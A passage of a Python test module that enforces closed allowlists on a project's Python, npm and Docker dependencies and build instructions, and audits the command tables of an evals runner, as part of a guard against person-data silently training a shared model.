"""Phase 3 (§7 OWED, P3-6): zero-DB no-silent-model-training guard (v2).

Enforces the §7 promise: "Person-data never trains a shared model silently."

Clean-slate v2 architecture built around CLOSED POSITIVE ALLOWLISTS and
REAL RUNTIME BOUNDARY ENFORCEMENT rather than expandable denylists:

  1. Supply-chain & container allowlists:
       - `packages/spine/pyproject.toml` (closed top-level sections, closed
         runtime + test package allowlist, strict `==` pins, zero URL/VCS specs)
       - `road/requirements.txt` (hash-pinned binary-only, closed package
         allowlist matching the 27 locked distributions)
       - `web/package.json` & `web/package-lock.json` (closed dependency +
         transitive lockfile allowlists, strict semver specs, npmjs registry
         only, no links/git/shorthand/unexpected install scripts)
       - `Dockerfile` (digest-pinned base images, closed `COPY`/`RUN`/`ENV`
         allowlists, zero `ADD`/`ARG`)
  2. Closed shipped-tree discovery:
       - `packages/`: scans EVERY `.py` file excluding ONLY the exact 3-tuple
         prefix `("packages", "spine", "tests")`, while forbidding ALL `tests`
         imports everywhere in shipped `packages/`.
       - `evals/`: scans EVERY `.py` file with `forbid_test_imports=True`
         (exact 1-entry audited allowlist for `grade_private_twin.py` importing
         `corpus_harness`), audits module-level `GATES`/`GATE_CHECKS` command
         tuples in `evals/run_evals.py`, and audits `evals/tranche/run62.sh`.
       - `web/`: scans EVERY shipped `.ts`, `.tsx`, `.js`, `.jsx`, `.mts`,
         `.cts`, `.mjs`, `.cjs`, `.css`, `.html` file (including `web/public/`,
         `web/vendor/`, `web/vite.config.*`, `web/index.html` with WHATWG
         backslash URL normalization) using the real TypeScript compiler API
         (`web/node_modules/typescript`), banning imports of `.test.`/`.spec.`/
         `.fixture.` files from shipped web code.
  3. Closed Python reflection, import, payload, egress-seam & Invariant D
     person-data export guards:
       - Closed positive top-level import allowlist for `packages/` and `evals/`.
       - Unconditional ban on `globals`/`locals`/`eval`/`exec`/`compile`/
         `__import__`/`setattr`/`delattr`; closed site allowlist for `vars` and
         dynamic `getattr`; gated `ast.Import` + `ast.ImportFrom` on model and
         egress seams (`understand.client`, `understand.provider`,
         `wire_transport`, `api.oidc`, `proof.tsa`, `proof.export`).
       - Unified AST expression resolver covering Python 3.14 PEP 750
         `ast.TemplateStr`, `ast.JoinedStr`, `ast.MatchAs`, `[::-1]` slices,
         `bytes.fromhex().decode()`, `base64`, `"".join(reversed(...))`,
         Pydantic `BaseModel` / class training flags, and variable-backed
         `dict(zip(...))` / `dict.fromkeys(...)` / `ast.DictComp`.
       - Dedicated fail-closed destination/egress AST audits for all 5 audited
         non-model outbound seams (`canary62`, `alert_port`, `wire_transport`,
         `api/oidc.py` + `api/session.py`, `proof/tsa.py`).
       - Invariant D person-data export guard with `console.queue` and
         `spine.events` in `PERSON_DATA_TABLES`, unified Pass-1/Pass-2 table
         extraction, alias-tracked file writes (`w = open`, `wt = Path(...).write_text`,
         `o = os`, unbound `Path.open(p, 'w')`, `write_export`), and strict
         zero-arg `TemporaryDirectory` + `ast.MatchAs`-aware ephemeral-write
         verification.
  4. Real runtime wire & pipeline boundary verification:
       - Exercises production `tls=True` + default `(host, 443)` through
         `router.build_call` and real `http.client.HTTPSConnection` against an
         ephemeral local TLS server for all 3 registered providers, verifying
         decrypted HTTP method, path, headers, and JSON body against closed
         positive allowlists.
       - Executes real `packages.spine.understand.pipeline.run_pipeline` and
         `_round_prompts` at runtime, proving real person-data in prompts
         (`str` and `Prompt(system, user)`) and `input_refs` is actively
         refused before any model call.
"""
from __future__ import annotations

import ast
import base64
import binascii
import codecs
import html.parser
import importlib.util
import json
import os
import pathlib
import re
import shlex
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import tomllib
import unittest
import urllib.parse
from contextlib import contextmanager
from unittest import mock

REPO_ROOT = pathlib.Path(__file__).resolve().parents[3]
PACKAGES_DIR = REPO_ROOT / "packages"
EVALS_DIR = REPO_ROOT / "evals"
WEB_DIR = REPO_ROOT / "web"

# Python 3.14 PEP 750 AST nodes (None on < 3.14).
_AST_TEMPLATE_STR = getattr(ast, "TemplateStr", None)
_AST_INTERPOLATION = getattr(ast, "Interpolation", None)

# ---------------------------------------------------------------------------
# 1. Closed Positive Supply-Chain & Container Allowlists
# ---------------------------------------------------------------------------

ALLOWED_PYPROJECT_SECTIONS: frozenset[str] = frozenset({"project"})
ALLOWED_PYPROJECT_PROJECT_KEYS: frozenset[str] = frozenset({
    "name", "version", "description", "requires-python",
    "dependencies", "optional-dependencies",
})
ALLOWED_PYPROJECT_RUNTIME_DEPS: frozenset[str] = frozenset({
    "psycopg", "fastapi", "uvicorn", "procrastinate",
})
ALLOWED_PY_EXTRAS: dict[str, frozenset[str]] = {
    "psycopg": frozenset({"binary"}),
}
ALLOWED_PYPROJECT_OPTIONAL_GROUPS: dict[str, frozenset[str]] = {
    "test": frozenset({"httpx"}),
}
_PEP508_EXACT_PIN_RE = re.compile(
    r"^(?P<name>[A-Za-z0-9][A-Za-z0-9._-]*)"
    r"(?:\[(?P<extras>[A-Za-z0-9._,-]+)\])?"
    r"==(?P<ver>[0-9]+(?:\.[0-9]+)*(?:[A-Za-z0-9._+-]*)?)$"
)

ALLOWED_REQUIREMENTS_PACKAGES: frozenset[str] = frozenset({
    "annotated-doc",
    "annotated-types",
    "anyio",
    "asgiref",
    "attrs",
    "bcrypt",
    "certifi",
    "click",
    "croniter",
    "fastapi",
    "h11",
    "httpcore",
    "httpx",
    "idna",
    "packaging",
    "procrastinate",
    "psycopg",
    "psycopg-binary",
    "psycopg-pool",
    "pydantic",
    "pydantic-core",
    "python-dateutil",
    "starlette",
    "typing-extensions",
    "typing-inspection",
    "tzdata",
    "uvicorn",
})
_SHA256_HASH_RE = re.compile(r"^--hash=sha256:[0-9a-f]{64}$")

ALLOWED_NPM_DEPENDENCIES: frozenset[str] = frozenset({
    "@tanstack/react-router",
    "react",
    "react-dom",
})
ALLOWED_NPM_DEV_DEPENDENCIES: frozenset[str] = frozenset({
    "@testing-library/dom",
    "@testing-library/react",
    "@types/react",
    "@types/react-dom",
    "@vitejs/plugin-react",
    "axe-core",
    "dom-accessibility-api",
    "jsdom",
    "typescript",
    "vite",
    "vitest",
})
ALLOWED_NPM_SCRIPTS: dict[str, str] = {
    "dev": "vite",
    "build": "tsc -b && vite build",
    "preview": "vite preview",
    "test": "vitest run --reporter=verbose",
}
_STRICT_NPM_SEMVER_RE = re.compile(
    r"^[\^~]?\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?$"
)
FORBIDDEN_NPM_MANIFEST_KEYS: frozenset[str] = frozenset({
    "optionalDependencies",
    "peerDependencies",
    "bundledDependencies",
    "bundleDependencies",
    "overrides",
    "resolutions",
    "workspaces",
})
ALLOWED_NPM_LOCK_INSTALL_SCRIPT_PACKAGES: frozenset[str] = frozenset({
    "fsevents",
})
ALLOWED_NPM_LOCK_PACKAGES: frozenset[str] = frozenset({
    "@asamuzakjp/css-color",
    "@asamuzakjp/dom-selector",
    "@babel/code-frame",
    "@babel/compat-data",
    "@babel/core",
    "@babel/generator",
    "@babel/helper-compilation-targets",
    "@babel/helper-globals",
    "@babel/helper-module-imports",
    "@babel/helper-module-transforms",
    "@babel/helper-plugin-utils",
    "@babel/helper-string-parser",
    "@babel/helper-validator-identifier",
    "@babel/helper-validator-option",
    "@babel/helpers",
    "@babel/parser",
    "@babel/plugin-transform-react-jsx-self",
    "@babel/plugin-transform-react-jsx-source",
    "@babel/runtime",
    "@babel/template",
    "@babel/traverse",
    "@babel/types",
    "@bramus/specificity",
    "@csstools/color-helpers",
    "@csstools/css-calc",
    "@csstools/css-color-parser",
    "@csstools/css-parser-algorithms",
    "@csstools/css-syntax-patches-for-csstree",
    "@csstools/css-tokenizer",
    "@exodus/bytes",
    "@jridgewell/gen-mapping",
    "@jridgewell/remapping",
    "@jridgewell/resolve-uri",
    "@jridgewell/sourcemap-codec",
    "@jridgewell/trace-mapping",
    "@oxc-project/types",
    "@rolldown/binding-android-arm64",
    "@rolldown/binding-darwin-arm64",
    "@rolldown/binding-darwin-x64",
    "@rolldown/binding-freebsd-x64",
    "@rolldown/binding-linux-arm-gnueabihf",
    "@rolldown/binding-linux-arm64-gnu",
    "@rolldown/binding-linux-arm64-musl",
    "@rolldown/binding-linux-ppc64-gnu",
    "@rolldown/binding-linux-s390x-gnu",
    "@rolldown/binding-linux-x64-gnu",
    "@rolldown/binding-linux-x64-musl",
    "@rolldown/binding-openharmony-arm64",
    "@rolldown/binding-win32-arm64-msvc",
    "@rolldown/binding-win32-x64-msvc",
    "@rolldown/pluginutils",
    "@standard-schema/spec",
    "@tanstack/history",
    "@tanstack/react-router",
    "@tanstack/react-store",
    "@tanstack/router-core",
    "@tanstack/store",
    "@testing-library/dom",
    "@testing-library/react",
    "@types/aria-query",
    "@types/babel__core",
    "@types/babel__generator",
    "@types/babel__template",
    "@types/babel__traverse",
    "@types/chai",
    "@types/deep-eql",
    "@types/estree",
    "@types/react",
    "@types/react-dom",
    "@vitejs/plugin-react",
    "@vitest/expect",
    "@vitest/mocker",
    "@vitest/pretty-format",
    "@vitest/runner",
    "@vitest/snapshot",
    "@vitest/spy",
    "@vitest/utils",
    "ansi-regex",
    "ansi-styles",
    "aria-query",
    "assertion-error",
    "axe-core",
    "baseline-browser-mapping",
    "bidi-js",
    "browserslist",
    "caniuse-lite",
    "chai",
    "convert-source-map",
    "cookie-es",
    "css-tree",
    "csstype",
    "data-urls",
    "debug",
    "decimal.js",
    "dequal",
    "detect-libc",
    "dom-accessibility-api",
    "electron-to-chromium",
    "entities",
    "es-module-lexer",
    "escalade",
    "estree-walker",
    "expect-type",
    "fdir",
    "fsevents",
    "gensync",
    "html-encoding-sniffer",
    "is-potential-custom-element-name",
    "isbot",
    "js-tokens",
    "jsdom",
    "jsesc",
    "json5",
    "lightningcss",
    "lightningcss-android-arm64",
    "lightningcss-darwin-arm64",
    "lightningcss-darwin-x64",
    "lightningcss-freebsd-x64",
    "lightningcss-linux-arm-gnueabihf",
    "lightningcss-linux-arm64-gnu",
    "lightningcss-linux-arm64-musl",
    "lightningcss-linux-x64-gnu",
    "lightningcss-linux-x64-musl",
    "lightningcss-win32-arm64-msvc",
    "lightningcss-win32-x64-msvc",
    "lru-cache",
    "lz-string",
    "magic-string",
    "mdn-data",
    "ms",
    "nanoid",
    "node-releases",
    "obug",
    "parse5",
    "pathe",
    "picocolors",
    "picomatch",
    "postcss",
    "pretty-format",
    "punycode",
    "react",
    "react-dom",
    "react-is",
    "react-refresh",
    "require-from-string",
    "rolldown",
    "saxes",
    "scheduler",
    "semver",
    "seroval",
    "seroval-plugins",
    "siginfo",
    "source-map-js",
    "stackback",
    "std-env",
    "symbol-tree",
    "tinybench",
    "tinyexec",
    "tinyglobby",
    "tinyrainbow",
    "tldts",
    "tldts-core",
    "tough-cookie",
    "tr46",
    "typescript",
    "undici",
    "update-browserslist-db",
    "use-sync-external-store",
    "vite",
    "vitest",
    "w3c-xmlserializer",
    "webidl-conversions",
    "whatwg-mimetype",
    "whatwg-url",
    "why-is-node-running",
    "xml-name-validator",
    "xmlchars",
    "yallist",
})

ALLOWED_DOCKERFILE_BASE_IMAGES: frozenset[str] = frozenset({
    "node:26-slim",
    "python:3.14-slim",
})
ALLOWED_DOCKERFILE_COPY_SPECS: frozenset[tuple[str, ...]] = frozenset({
    ("web/package.json", "web/package-lock.json", "./"),
    ("web/", "./"),
    ("packages/", "./packages/"),
    ("--from=console", "/web/dist", "./web/dist"),
})
ALLOWED_DOCKERFILE_ENV_KEYS: frozenset[str] = frozenset({
    "PYTHONUNBUFFERED",
    "PYTHONDONTWRITEBYTECODE",
})
ALLOWED_DOCKERFILE_INSTRUCTIONS: frozenset[str] = frozenset({
    "FROM", "WORKDIR", "COPY", "RUN", "ENV", "USER", "EXPOSE", "CMD",
})
ALLOWED_DOCKERFILE_WORKDIRS: frozenset[str] = frozenset({"/web", "/app"})
ALLOWED_DOCKERFILE_USERS: frozenset[str] = frozenset({"spine"})
ALLOWED_DOCKERFILE_EXPOSES: frozenset[str] = frozenset({"8000"})
ALLOWED_DOCKERFILE_CMD: str = (
    '["uvicorn", "packages.spine.api.app:app", "--host", "0.0.0.0", "--port", "8000"]'
)


def _norm_pkg(name: str) -> str:
    return re.sub(r"[-_.]+", "-", name).lower()


def _check_py_extras(pkg: str, extras_raw: str | None, source: str, spec: str) -> str | None:
    if not extras_raw:
        return None
    extras = {_norm_pkg(e.strip()) for e in extras_raw.split(",") if e.strip()}
    allowed = ALLOWED_PY_EXTRAS.get(pkg, frozenset())
    extra_bad = extras - allowed
    if extra_bad:
        return f"{source}: unallowlisted extras {sorted(extra_bad)} on {pkg!r} ({spec!r})"
    return None


def scan_pyproject_toml(text: str, source: str = "packages/spine/pyproject.toml") -> list[str]:
    findings: list[str] = []
    try:
        data = tomllib.loads(text)
    except Exception as exc:
        return [f"{source}: invalid TOML ({type(exc).__name__})"]
    if not isinstance(data, dict):
        return [f"{source}: root must be a TOML table"]

    extra_sections = set(data.keys()) - ALLOWED_PYPROJECT_SECTIONS
    if extra_sections:
        findings.append(
            f"{source}: unallowlisted top-level section(s) {sorted(extra_sections)}"
        )

    project = data.get("project")
    if not isinstance(project, dict):
        findings.append(f"{source}: missing [project] table")
        return findings

    extra_keys = set(project.keys()) - ALLOWED_PYPROJECT_PROJECT_KEYS
    if extra_keys:
        findings.append(
            f"{source}: unallowlisted [project] key(s) {sorted(extra_keys)}"
        )

    deps = project.get("dependencies")
    if not isinstance(deps, list):
        findings.append(f"{source}: [project].dependencies must be a list")
    else:
        for spec in deps:
            if not isinstance(spec, str):
                findings.append(f"{source}: non-string dependency spec {spec!r}")
                continue
            m = _PEP508_EXACT_PIN_RE.match(spec.strip())
            if not m:
                findings.append(
                    f"{source}: dependency spec {spec!r} is not a strict == pin "
                    "(direct URLs, VCS, paths, and unpinned ranges are forbidden)"
                )
                continue
            pkg = _norm_pkg(m.group("name"))
            if pkg not in ALLOWED_PYPROJECT_RUNTIME_DEPS:
                findings.append(
                    f"{source}: unallowlisted runtime dependency {pkg!r} ({spec!r})"
                )
            extra_err = _check_py_extras(pkg, m.group("extras"), source, spec)
            if extra_err:
                findings.append(extra_err)

    opt = project.get("optional-dependencies", {})
    if not isinstance(opt, dict):
        findings.append(f"{source}: optional-dependencies must be a table")
    else:
        for group, items in opt.items():
            if group not in ALLOWED_PYPROJECT_OPTIONAL_GROUPS:
                findings.append(
                    f"{source}: unallowlisted optional-dependencies group {group!r}"
                )
                continue
            if not isinstance(items, list):
                findings.append(
                    f"{source}: optional-dependencies.{group} must be a list"
                )
                continue
            allowed_group = ALLOWED_PYPROJECT_OPTIONAL_GROUPS[group]
            for spec in items:
                if not isinstance(spec, str):
                    findings.append(
                        f"{source}: non-string optional dep {spec!r}"
                    )
                    continue
                m = _PEP508_EXACT_PIN_RE.match(spec.strip())
                if not m:
                    findings.append(
                        f"{source}: optional dep {spec!r} is not a strict == pin"
                    )
                    continue
                pkg = _norm_pkg(m.group("name"))
                if pkg not in allowed_group:
                    findings.append(
                        f"{source}: unallowlisted optional dep {pkg!r} in group {group!r}"
                    )
                extra_err = _check_py_extras(pkg, m.group("extras"), source, spec)
                if extra_err:
                    findings.append(extra_err)
    return findings


def scan_requirements_txt(text: str, source: str = "road/requirements.txt") -> list[str]:
    findings: list[str] = []
    joined = re.sub(r"\\\r?\n", " ", text)
    saw_require_hashes = False
    saw_only_binary = False
    for lineno, raw_line in enumerate(joined.splitlines(), 1):
        line = raw_line.split("#", 1)[0].strip()
        if not line:
            continue
        tokens = line.split()
        if tokens[0] == "--require-hashes" and len(tokens) == 1:
            saw_require_hashes = True
            continue
        if tokens[0] == "--only-binary=:all:" and len(tokens) == 1:
            saw_only_binary = True
            continue
        if tokens[0].startswith("-"):
            findings.append(
                f"{source}:L{lineno}: unallowlisted pip option {line!r}"
            )
            continue
        spec = tokens[0]
        m = _PEP508_EXACT_PIN_RE.match(spec)
        if not m:
            findings.append(
                f"{source}:L{lineno}: requirement {spec!r} is not a strict == pin"
            )
            continue
        pkg = _norm_pkg(m.group("name"))
        if pkg not in ALLOWED_REQUIREMENTS_PACKAGES:
            findings.append(
                f"{source}:L{lineno}: unallowlisted package {pkg!r}"
            )
        extra_err = _check_py_extras(pkg, m.group("extras"), f"{source}:L{lineno}", spec)
        if extra_err:
            findings.append(extra_err)
        hashes = tokens[1:]
        if not hashes:
            findings.append(
                f"{source}:L{lineno}: requirement {pkg!r} missing --hash=sha256:..."
            )
        for tok in hashes:
            if not _SHA256_HASH_RE.match(tok):
                findings.append(
                    f"{source}:L{lineno}: invalid/unallowlisted token {tok!r} on {pkg!r}"
                )
    if not saw_require_hashes:
        findings.append(f"{source}: missing required --require-hashes directive")
    if not saw_only_binary:
        findings.append(f"{source}: missing required --only-binary=:all: directive")
    return findings


def scan_package_json(text: str, source: str = "web/package.json") -> list[str]:
    findings: list[str] = []
    try:
        data = json.loads(text)
    except Exception as exc:
        return [f"{source}: invalid JSON ({type(exc).__name__})"]
    if not isinstance(data, dict):
        return [f"{source}: root must be a JSON object"]

    for forbidden_key in sorted(FORBIDDEN_NPM_MANIFEST_KEYS):
        if forbidden_key in data:
            findings.append(
                f"{source}: forbidden manifest section {forbidden_key!r}"
            )

    scripts = data.get("scripts")
    if not isinstance(scripts, dict):
        findings.append(f"{source}: missing scripts object")
    else:
        for name, cmd in scripts.items():
            if ALLOWED_NPM_SCRIPTS.get(name) != cmd:
                findings.append(
                    f"{source}: unallowlisted script {name!r}: {cmd!r}"
                )

    for section, allowed in (
        ("dependencies", ALLOWED_NPM_DEPENDENCIES),
        ("devDependencies", ALLOWED_NPM_DEV_DEPENDENCIES),
    ):
        table = data.get(section)
        if not isinstance(table, dict):
            findings.append(f"{source}: missing {section} object")
            continue
        for pkg, spec in table.items():
            if pkg not in allowed:
                findings.append(
                    f"{source}: unallowlisted {section} package {pkg!r}"
                )
            if not isinstance(spec, str) or not _STRICT_NPM_SEMVER_RE.match(spec):
                findings.append(
                    f"{source}: non-semver spec for {pkg!r}: {spec!r} "
                    "(GitHub shorthand, link:, file:, git/ssh URLs are forbidden)"
                )
    return findings


def scan_package_lock_json(text: str, source: str = "web/package-lock.json") -> list[str]:
    findings: list[str] = []
    try:
        data = json.loads(text)
    except Exception as exc:
        return [f"{source}: invalid JSON ({type(exc).__name__})"]
    if not isinstance(data, dict):
        return [f"{source}: root must be a JSON object"]
    if data.get("lockfileVersion") != 3:
        findings.append(
            f"{source}: expected lockfileVersion 3, got {data.get('lockfileVersion')!r}"
        )
    extra_top = set(data.keys()) - {"name", "version", "lockfileVersion", "requires", "packages"}
    if extra_top:
        findings.append(f"{source}: unallowlisted top-level lockfile keys {sorted(extra_top)}")
    packages = data.get("packages")
    if not isinstance(packages, dict) or "" not in packages:
        return [f"{source}: missing packages[''] root entry"]

    root_entry = packages[""]
    for forbidden_key in sorted(FORBIDDEN_NPM_MANIFEST_KEYS):
        if forbidden_key in root_entry:
            findings.append(
                f"{source}: forbidden root lockfile section {forbidden_key!r}"
            )
    for section, allowed in (
        ("dependencies", ALLOWED_NPM_DEPENDENCIES),
        ("devDependencies", ALLOWED_NPM_DEV_DEPENDENCIES),
    ):
        table = root_entry.get(section, {})
        if not isinstance(table, dict):
            findings.append(f"{source}: root {section} must be an object")
            continue
        for pkg, spec in table.items():
            if pkg not in allowed:
                findings.append(
                    f"{source}: unallowlisted root {section} package {pkg!r}"
                )
            if not isinstance(spec, str) or not _STRICT_NPM_SEMVER_RE.match(spec):
                findings.append(
                    f"{source}: non-semver root spec for {pkg!r}: {spec!r}"
                )

    for key, entry in packages.items():
        if key == "":
            continue
        if not isinstance(entry, dict):
            findings.append(f"{source}: non-object lockfile entry {key!r}")
            continue
        if not key.startswith("node_modules/"):
            findings.append(f"{source}: entry outside node_modules/: {key!r}")
            continue
        if entry.get("link"):
            findings.append(f"{source}: forbidden symlink/workspace entry {key!r}")
        pkg_name = key.rsplit("node_modules/", 1)[-1]
        if pkg_name not in ALLOWED_NPM_LOCK_PACKAGES:
            findings.append(
                f"{source}: unallowlisted transitive package {pkg_name!r} ({key})"
            )
        version = entry.get("version")
        resolved = entry.get("resolved")
        if (
            not isinstance(version, str)
            or not version
            or any(c in version for c in ("/", "\\", "..", "?", "#"))
        ):
            findings.append(
                f"{source}: invalid version for {pkg_name!r}: {version!r}"
            )
        else:
            unscoped = pkg_name.split("/", 1)[1] if (pkg_name.startswith("@") and "/" in pkg_name) else pkg_name
            expected_resolved = f"https://registry.npmjs.org/{pkg_name}/-/{unscoped}-{version}.tgz"
            if resolved != expected_resolved:
                findings.append(
                    f"{source}: resolved URL for {pkg_name!r} must be {expected_resolved!r}, got {resolved!r}"
                )
        integrity = entry.get("integrity")
        if not isinstance(integrity, str) or not (
            integrity.startswith("sha512-") or integrity.startswith("sha256-")
        ):
            findings.append(
                f"{source}: missing sha512/sha256 integrity for {pkg_name!r}"
            )
        if entry.get("hasInstallScript") and pkg_name not in ALLOWED_NPM_LOCK_INSTALL_SCRIPT_PACKAGES:
            findings.append(
                f"{source}: unallowlisted install script on package {pkg_name!r}"
            )
    return findings


_DOCKERFILE_PARSER_DIRECTIVE_RE = re.compile(
    r"^#\s*(?:syntax|escape|check)\s*=", re.I
)


def _parse_dockerfile_instructions(text: str) -> tuple[list[tuple[int, str, str]], list[tuple[int, str]]]:
    """Join Dockerfile backslash continuations; also detect BuildKit parser directives."""
    out: list[tuple[int, str, str]] = []
    directives: list[tuple[int, str]] = []
    lines = text.splitlines()
    idx = 0
    while idx < len(lines):
        start_line = idx + 1
        raw = lines[idx].strip()
        idx += 1
        if not raw:
            continue
        if raw.startswith("#"):
            if _DOCKERFILE_PARSER_DIRECTIVE_RE.match(raw):
                directives.append((start_line, raw))
            continue
        parts = [raw]
        while parts[-1].endswith("\\") and idx < len(lines):
            parts[-1] = parts[-1][:-1].rstrip()
            nxt = lines[idx].strip()
            idx += 1
            if not nxt or nxt.startswith("#"):
                continue
            parts.append(nxt)
        combined = " ".join(p for p in parts if p)
        head, _, rest = combined.partition(" ")
        out.append((start_line, head.upper(), rest.strip()))
    return out, directives


def scan_dockerfile(text: str, source: str = "Dockerfile") -> list[str]:
    findings: list[str] = []
    instructions, directives = _parse_dockerfile_instructions(text)
    for dline, dtext in directives:
        findings.append(
            f"{source}:L{dline}: forbidden Dockerfile BuildKit parser directive {dtext!r}"
        )
    if not instructions:
        return findings or [f"{source}: empty Dockerfile"]

    for lineno, instr, rest in instructions:
        if instr not in ALLOWED_DOCKERFILE_INSTRUCTIONS:
            findings.append(
                f"{source}:L{lineno}: forbidden Dockerfile instruction {instr}"
            )
            continue
        if instr == "FROM":
            tokens = rest.split()
            if not tokens:
                findings.append(f"{source}:L{lineno}: empty FROM")
                continue
            img = tokens[0]
            if "@sha256:" not in img:
                findings.append(
                    f"{source}:L{lineno}: FROM image not pinned by sha256 digest: {img!r}"
                )
                continue
            base_name, digest = img.split("@sha256:", 1)
            if base_name not in ALLOWED_DOCKERFILE_BASE_IMAGES:
                findings.append(
                    f"{source}:L{lineno}: unallowlisted base image {base_name!r}"
                )
            if not re.fullmatch(r"[0-9a-f]{64}", digest):
                findings.append(
                    f"{source}:L{lineno}: malformed sha256 digest in FROM"
                )
        elif instr == "COPY":
            try:
                tokens = tuple(shlex.split(rest))
            except ValueError as exc:
                findings.append(f"{source}:L{lineno}: unparseable COPY ({exc})")
                continue
            if tokens not in ALLOWED_DOCKERFILE_COPY_SPECS:
                findings.append(
                    f"{source}:L{lineno}: unallowlisted COPY instruction {tokens!r}"
                )
        elif instr == "ENV":
            try:
                tokens = shlex.split(rest)
            except ValueError as exc:
                findings.append(f"{source}:L{lineno}: unparseable ENV ({exc})")
                continue
            for tok in tokens:
                key, eq, _val = tok.partition("=")
                if not eq or key not in ALLOWED_DOCKERFILE_ENV_KEYS:
                    findings.append(
                        f"{source}:L{lineno}: unallowlisted ENV entry {tok!r}"
                    )
        elif instr == "RUN":
            if rest in (
                "npm ci",
                "npm run build",
                "useradd --create-home --shell /usr/sbin/nologin spine",
            ):
                continue
            try:
                tokens = shlex.split(rest)
            except ValueError as exc:
                findings.append(f"{source}:L{lineno}: unparseable RUN ({exc})")
                continue
            if (
                len(tokens) >= 4
                and tokens[0] == "pip"
                and tokens[1] == "install"
                and tokens[2] == "--no-cache-dir"
            ):
                pkg_specs = tokens[3:]
                seen_pkgs: set[str] = set()
                for spec in pkg_specs:
                    if spec.startswith("-"):
                        findings.append(
                            f"{source}:L{lineno}: unallowlisted pip flag {spec!r}"
                        )
                        continue
                    m = _PEP508_EXACT_PIN_RE.match(spec)
                    if not m:
                        findings.append(
                            f"{source}:L{lineno}: pip spec {spec!r} is not a strict == pin"
                        )
                        continue
                    pkg = _norm_pkg(m.group("name"))
                    if pkg not in ALLOWED_PYPROJECT_RUNTIME_DEPS:
                        findings.append(
                            f"{source}:L{lineno}: unallowlisted pip package {pkg!r}"
                        )
                    extra_err = _check_py_extras(pkg, m.group("extras"), f"{source}:L{lineno}", spec)
                    if extra_err:
                        findings.append(extra_err)
                    seen_pkgs.add(pkg)
                if seen_pkgs != ALLOWED_PYPROJECT_RUNTIME_DEPS:
                    findings.append(
                        f"{source}:L{lineno}: pip install set {sorted(seen_pkgs)} "
                        f"differs from allowed runtime deps {sorted(ALLOWED_PYPROJECT_RUNTIME_DEPS)}"
                    )
            else:
                findings.append(
                    f"{source}:L{lineno}: unallowlisted RUN command {rest!r}"
                )
        elif instr == "WORKDIR":
            if rest not in ALLOWED_DOCKERFILE_WORKDIRS:
                findings.append(f"{source}:L{lineno}: unallowlisted WORKDIR {rest!r}")
        elif instr == "USER":
            if rest not in ALLOWED_DOCKERFILE_USERS:
                findings.append(f"{source}:L{lineno}: unallowlisted USER {rest!r}")
        elif instr == "EXPOSE":
            if rest not in ALLOWED_DOCKERFILE_EXPOSES:
                findings.append(f"{source}:L{lineno}: unallowlisted EXPOSE {rest!r}")
        elif instr == "CMD":
            if rest != ALLOWED_DOCKERFILE_CMD:
                findings.append(f"{source}:L{lineno}: unallowlisted CMD {rest!r}")
    return findings


# ---------------------------------------------------------------------------
# 2. Closed Shipped-Tree Discovery & Evals Command/Script Audits
# ---------------------------------------------------------------------------

def iter_shipped_packages_python(root: pathlib.Path = REPO_ROOT) -> list[pathlib.Path]:
    """Return EVERY .py file under packages/ excluding ONLY packages/spine/tests/."""
    out: list[pathlib.Path] = []
    pkg_dir = root / "packages"
    if not pkg_dir.exists():
        return out
    for path in sorted(pkg_dir.rglob("*.py")):
        if "__pycache__" in path.parts:
            continue
        rel = path.relative_to(root)
        # Exact 3-tuple prefix exclusion ONLY — NEVER skip packages/tests/ or
        # packages/spine/understand/tests/!
        if rel.parts[:3] == ("packages", "spine", "tests"):
            continue
        out.append(path)
    return out


def iter_evals_python(root: pathlib.Path = REPO_ROOT) -> list[pathlib.Path]:
    """Return EVERY .py file under evals/ (including any nested tests dir)."""
    out: list[pathlib.Path] = []
    evals_dir = root / "evals"
    if not evals_dir.exists():
        return out
    for path in sorted(evals_dir.rglob("*.py")):
        if "__pycache__" in path.parts:
            continue
        out.append(path)
    return out


ALLOWED_RUN_EVALS_GATES: dict[str, str] = {
    "canon-pins": "python3 evals/check_pins.py",
    "spine-statespec": "python3 evals/statespec_shards.py",
    "db-apply": "python3 db/apply_harness.py",
}
ALLOWED_RUN_EVALS_GATE_CHECKS: dict[str, str] = {
    "notice-invariants": "python3 -m unittest packages.spine.tests.test_console_notices",
    "judgment-invariants": "<schema test: every adverse judgment carries authority citation + bounds-check + reason + appeal path>",
    "action-plane-typed": "python3 -m unittest packages.spine.tests.test_understand",
    "policy-floors": "python3 -m unittest packages.spine.tests.test_policy_floors",
    "pii-lint": "python3 -m unittest packages.spine.tests.test_fictional_register packages.spine.tests.test_pii",
    "exit-drill": "<Gate 4: export + rebuild drill fresh within the quarter>",
}


def scan_run_evals_gates(source_text: str, filename: str = "evals/run_evals.py") -> list[str]:
    """Audit module-level GATES and GATE_CHECKS tuples in evals/run_evals.py."""
    findings: list[str] = []
    try:
        tree = ast.parse(source_text, filename=filename)
    except SyntaxError as exc:
        return [f"{filename}: syntax error ({exc})"]

    found_tables: dict[str, ast.AST] = {}
    for stmt in tree.body:
        target_name = None
        value_node = None
        if isinstance(stmt, ast.AnnAssign) and isinstance(stmt.target, ast.Name):
            target_name = stmt.target.id
            value_node = stmt.value
        elif isinstance(stmt, ast.Assign) and len(stmt.targets) == 1 and isinstance(stmt.targets[0], ast.Name):
            target_name = stmt.targets[0].id
            value_node = stmt.value
        if target_name in ("GATES", "GATE_CHECKS") and value_node is not None:
            found_tables[target_name] = value_node

    for table_name, allowlist in (
        ("GATES", ALLOWED_RUN_EVALS_GATES),
        ("GATE_CHECKS", ALLOWED_RUN_EVALS_GATE_CHECKS),
    ):
        node = found_tables.get(table_name)
        if node is None:
            findings.append(f"{filename}: missing module-level {table_name}")
            continue
        if not isinstance(node, (ast.List, ast.Tuple)):
            findings.append(f"{filename}: {table_name} must be a static list/tuple")
            continue
        for idx, elt in enumerate(node.elts):
            if (
                not isinstance(elt, ast.Tuple)
                or len(elt.elts) != 2
                or not all(isinstance(x, ast.Constant) and isinstance(x.value, str) for x in elt.elts)
            ):
                findings.append(
                    f"{filename}: {table_name}[{idx}] is not a static (str, str) tuple"
                )
                continue
            label = elt.elts[0].value
            cmd = elt.elts[1].value
            expected = allowlist.get(label)
            if expected is None:
                findings.append(
                    f"{filename}: unallowlisted {table_name} entry ({label!r}, {cmd!r})"
                )
            elif cmd != expected:
                findings.append(
                    f"{filename}: modified {table_name} command for {label!r}: {cmd!r}"
                )

    # Forbid ANY mutation/reassignment of GATES, GATE_CHECKS, or CASES anywhere in the module
